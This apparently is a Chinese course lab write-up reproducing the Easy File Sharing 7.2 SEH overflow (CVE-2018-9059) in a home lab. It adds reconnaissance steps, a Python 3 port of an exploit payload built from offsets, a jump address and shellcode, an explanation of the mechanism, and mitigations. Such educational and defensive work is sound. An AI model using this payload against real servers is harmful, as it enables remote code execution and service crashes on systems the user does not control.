---
title: Easy File Sharing 7.2 远程溢出复现：从 HEAD 请求到弹出计算器
date: 2026-12-05 22:40:00
categories:
  - 渗透实验
tags:
  - Easy File Sharing
  - SEH
  - 缓冲区溢出
  - CVE-2018-9059
  - Python
  - PoC
---

一句话结论：**这不是一个"打不中"的漏洞，而是一个"环境不对就永远打不中"的漏洞。** 同一个 PoC，在中文路径下的 EFS 上只能看到 `Done...`；把安装目录挪到纯英文路径后，两分钟就弹出了计算器。

这篇记录课程第七章实验的完整过程：搭靶场、nmap 识别、searchsploit 找 PoC、把 Python2 脚本改成 Python3、打穿、以及过程中踩到的三个坑。

<!-- more -->

## 一、实验环境

| 角色 | 系统 | 地址 | 说明 |
| --- | --- | --- | --- |
| 攻击机 | Kali Linux 2026.2 | 192.168.71.133 | VMware 虚拟机，NAT（VMnet8） |
| 靶机 | Windows 11 专业版 | 192.168.56.1 | 宿主机上的 VirtualBox Host-Only 网卡 |
| 目标服务 | Easy File Sharing Web Server 7.2 | 192.168.56.1:8000 | `fsws.exe`，HTTP 头自称 `Easy File Sharing Web Server v6.9` |

网络是两台虚拟机 + 宿主机组成的"三角"：Kali 走 VMnet8 到宿主机（192.168.71.1），宿主机上再有一块 192.168.56.1 的 Host-Only 网卡给靶机服务用。Kali 直接访问 192.168.56.1 是通的，所以攻击面统一写成 `192.168.56.1:8000`。

> 时区上有个小插曲：Kali 默认还是 UTC-5，`nmap` 输出里的时间比北京时间慢 13 小时，先 `timedatectl set-timezone Asia/Shanghai` 改过来，截图里的时间才对得上。

## 二、把靶场跑起来

安装 EFS 之后，Options 页做三件事：

1. **Port 改成 8000**，然后必须点 Port 右边那个 **Restart**——只改输入框不点按钮，服务仍然监听在 80，这是第一个坑；
2. 勾上 `Enable guest to login`、`Enable guest to register a new account`，保证访客能进虚拟目录；
3. 确认底部状态栏是 `[Web Server is online]`。

![EFS 配置为 8000 端口](https://0x1oly404-glitch.github.io/images/ch5-efs/01-efs-8000.png?v=1)

配置完先用浏览器确认动态页是活的：访问 `http://192.168.56.1:8000/vfolder.ghp`，能看到访客文件列表页才算正常。**这一步是后面能不能打穿的分水岭**——如果这里 404，PoC 发出去也只会得到一个安静的 `Done...`。

## 三、信息收集

```bash
nmap -sV -Pn -p 8000 192.168.56.1
```

![nmap 识别出 Easy File Sharing](https://0x1oly404-glitch.github.io/images/ch5-efs/02-nmap.png?v=1)

结果很干净：

```
8000/tcp open  http    Easy File Sharing Web Server httpd 6.9
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

`-Pn` 是必须的：Windows 防火墙对 ICMP 的回显策略不一定友好，跳过主机发现直接扫端口更稳。`-p 8000` 也是必须的——不指定端口时 nmap 扫默认的 1000 个端口，8000 不在里面，只会在 `-sV` 阶段对没响应的端口反复重传，最后打印一条 `giving up on port because retransmission cap hit (10)` 的警告。这条警告不是"目标不可达"，而是"这个端口没开、探测超时"，我第一次就被它误导过一次。

## 四、找 PoC

```bash
searchsploit Easy File Sharing
```

![searchsploit 结果](https://0x1oly404-glitch.github.io/images/ch5-efs/03-searchsploit.png?v=1)

和 7.2 版本相关的有三条值得记：

| EDB | 触发方式 | 说明 |
| --- | --- | --- |
| 39008.py | GET 请求 | 同类 SEH 溢出，Metasploit 模块用的就是它 |
| **39009.py** | **HEAD 请求** | 本次使用，PoC 最完整 |
| 42165 / 42186 / 44522 | POST / UserID | 另外几条溢出链，属于"同一家族的不同入口" |

这组 SEH 溢出在 2018 年被收录为 **CVE-2018-9059**。`39009.py` 的结构很简单：4061 字节填充 → 4 字节 nSEH → 4 字节 SEH → 19 字节 NOP → 109 字节弹计算器的 shellcode → 7 字节 NOP → 补齐到 4500 字节，然后拼成一条超长的 `HEAD` 请求发出去。

## 五、把 PoC 从 Python2 改成 Python3

Kali 2026.2 自带的是 Python 3.14，原脚本是 Python2 写法（`print "..."`、`str` 拼接、`s.send`），直接跑会报 `SyntaxError`。改动只有三类：

1. 所有字符串加 `b` 前缀，变成 bytes；
2. `print "x"` 改成 `print("x")`；
3. `send` 改成 `sendall`，避免大包只发出去一半。

核心载荷保持不变：

```python
buff  = b"A" * 4061
buff += b"\xeb\x0a\x90\x90"          # nSEH: jmp +0x0a
buff += b"\x98\x97\x01\x10"          # SEH: 0x10019798 -> pop/pop/ret
buff += b"\x90" * 19
buff += calc_shellcode                # 109 字节，弹 calc.exe
buff += b"\x90" * 7
buff += b"C" * (4500 - len(buff))
s.sendall(b"HEAD " + buff + b" HTTP/1.0\r\n\r\n")
```

## 六、打穿

```bash
cd /tmp
python3 39009_py3.py 192.168.56.1 8000
```

![PoC 执行输出](https://0x1oly404-glitch.github.io/images/ch5-efs/04-poc.png?v=1)

终端只有两行：

```
Connecting to: 192.168.56.1:8000
Done...
```

看起来什么都没发生，但三到五秒后靶机上会弹出计算器，紧接着 EFS 的进程就没了，浏览器刷新 `vfolder.ghp` 直接变成 `ERR_CONNECTION_REFUSED`：

![计算器弹出、服务拒绝连接](https://0x1oly404-glitch.github.io/images/ch5-efs/05-calc-crash.png?v=1)

这张图同时说明了两件事：**代码执行成功**（计算器是靶机进程里跑出来的）和 **服务崩溃**（SEH 被覆盖后原线程的状态已经不可恢复，`fsws.exe` 退出）。所以这个漏洞同时具备 RCE 和 DoS 两种效果——真实攻防里，攻击者通常不会满足于弹计算器，而是在 shellcode 里换成反弹 shell 或下载执行。

## 七、为什么会崩：SEH 覆盖的原理

EFS 处理 `HEAD` 请求时，把 URI 拷进一个固定大小的栈缓冲区，没有做长度检查。4500 字节的 URI 一路写下去，会依次覆盖：

```
[ 4061 字节填充 ][ nSEH 4 字节 ][ SEH 4 字节 ][ 19 字节 NOP ][ shellcode ][ 补齐 ]
                        ↑ 被覆盖成 jmp +0x0a        ↑ 被覆盖成 0x10019798
```

触发异常时，系统从 SEH 链里取出被覆盖的异常处理指针，跳到 `0x10019798`——那是一条 `pop/pop/ret` 指令（用来把栈指针抬到 nSEH 的位置）。`ret` 落到 nSEH 的 `\xeb\x0a` 上，短跳转再跳过 8 字节的 SEH 区域，正好落进 19 字节的 NOP 雪橇，滑到 shellcode 上开始执行。

这也是为什么 `\x20`、`\x2f` 这些字符不能出现在载荷里——它们是空格和斜杠，会把 HTTP 请求行截断。`39009.py` 的注释里专门标了 bad characters。

## 八、踩过的三个坑

**坑一：安装路径带中文，`.ghp` 全部 404。**
第一次装的时候目录是 `D:\25级信安网络渗透测试\实验工具\Easy File Sharing Web Server`。服务能起来、`login.htm` 能打开，但 `/vfolder.ghp`、`/forum.ghp` 一律 404，登录表单提交也没有响应。把整个目录复制到 `C:\EFS` 再启动，同样的请求立刻 200。推测是 EFS 的动态页处理器在解析安装路径时对非 ASCII 字符处理有问题。**所以实验环境一定要放在纯英文路径下**——这一点比换端口重要得多。

**坑二：端口只改输入框不点 Restart。**
界面显示 8000，`netstat` 里却是 80，PoC 打到 8000 自然没反应。改完端口必须点 Restart，或者直接改 `option.ini` 里的 `Port=` 再启动。

**坑三：打完一次，服务就没了。**
这是 SEH 溢出的正常副作用，不是 PoC 写错了。每复现一次都要重新启动 `fsws.exe`，并且在打之前确认 `vfolder.ghp` 是 200。

## 九、另一条路：Metasploit 模块

`exploit/windows/http/easyfilesharing_seh` 用的是 EDB-39008 的 GET 版本，参数只有 `RHOSTS` 和 `RPORT`。实测的结果是：模块能正常发出请求（`Exploit Sent`），靶机也确实崩了，但没有拿到 session——大概率是编码后的 meterpreter 载荷被杀软拦截，或者 GET 路径的栈布局和 HEAD 略有差异。所以最终以手工 PoC 的结果为准。这也说明一件事：**PoC 能打崩不等于能拿 shell，中间还隔着 AV/EDR 这一层。**

## 十、修复建议

从防守视角看，这个漏洞的修复并不复杂，难的是"老系统没人管"：

1. **升级或下线**：EFS 官方早已停止维护，7.2 之后的版本也没有彻底解决这类问题，最稳妥的做法是换掉；
2. **WAF / 反向代理限长**：在 Nginx 层限制请求行和 URI 长度（如 `large_client_header_buffers`），超长 HEAD 直接 414；
3. **编译缓解措施**：开启 SEHOP、ASLR、DEP，让"覆盖 SEH 再 pop/pop/ret"这条路走不通；
4. **最小权限**：服务以低权限账户运行，即使被打穿也拿不到管理员；
5. **网络隔离**：这类老服务不应该暴露在业务网段，更不该对公网开放。

## 十一、小结

这次实验最大的收获不是"弹了个计算器"，而是**学会先验证环境再做攻击**：

- 打之前先确认 `.ghp` 是 200，而不是看到 `Done...` 就以为成功；
- 端口、路径、防火墙这三个变量，任何一个不对，PoC 都会"静默失败"；
- 同一个漏洞在不同环境下的表现可能完全不同，参考别人的文章时要留意对方的环境细节。

实验做完，靶机上的 EFS 已经被我关掉了。最后提醒一句：这类复现只适合在自己的虚拟机里做，不要对着任何没有授权的目标发那条 4500 字节的 HEAD 请求。
